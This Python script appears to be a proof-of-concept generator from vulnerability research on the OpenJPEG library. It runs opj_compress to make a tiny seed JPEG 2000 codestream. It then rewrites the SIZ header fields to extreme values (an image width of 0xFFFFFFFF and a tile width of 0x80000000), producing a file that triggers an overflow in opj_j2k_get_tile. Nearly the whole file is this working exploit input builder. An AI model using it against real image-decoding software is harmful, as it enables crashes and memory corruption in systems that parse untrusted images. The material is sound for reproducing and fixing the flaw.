#!/usr/bin/env python3
"""Generate the case-008 J2K input that reaches opj_j2k_get_tile overflow."""

from __future__ import annotations

import argparse
import struct
import subprocess
from pathlib import Path


def put32(buf: bytearray, offset: int, value: int) -> None:
    buf[offset:offset + 4] = struct.pack(">I", value)


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--opj-compress", required=True)
    parser.add_argument("--out-dir", required=True)
    args = parser.parse_args()

    out_dir = Path(args.out_dir)
    out_dir.mkdir(parents=True, exist_ok=True)

    raw = out_dir / "case008_seed.raw"
    seed = out_dir / "case008_seed.j2k"
    mutated = out_dir / "case008_tile_overflow.j2k"

    raw.write_bytes(b"\x00")
    subprocess.run(
        [
            args.opj_compress,
            "-i",
            str(raw),
            "-o",
            str(seed),
            "-F",
            "1,1,1,8,u",
            "-n",
            "1",
        ],
        check=True,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )

    data = bytearray(seed.read_bytes())
    if data[:6] != bytes.fromhex("ff4fff510029"):
        raise RuntimeError("unexpected seed layout; SIZ marker offsets changed")

    put32(data, 8, 0xFFFFFFFF)   # Xsiz
    put32(data, 12, 1)           # Ysiz
    put32(data, 16, 0)           # X0siz
    put32(data, 20, 0)           # Y0siz
    put32(data, 24, 0x80000000)  # XTsiz: two huge horizontal tiles
    put32(data, 28, 1)           # YTsiz
    put32(data, 32, 0)           # XTOsiz
    put32(data, 36, 0)           # YTOsiz
    mutated.write_bytes(data)
    print(mutated)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
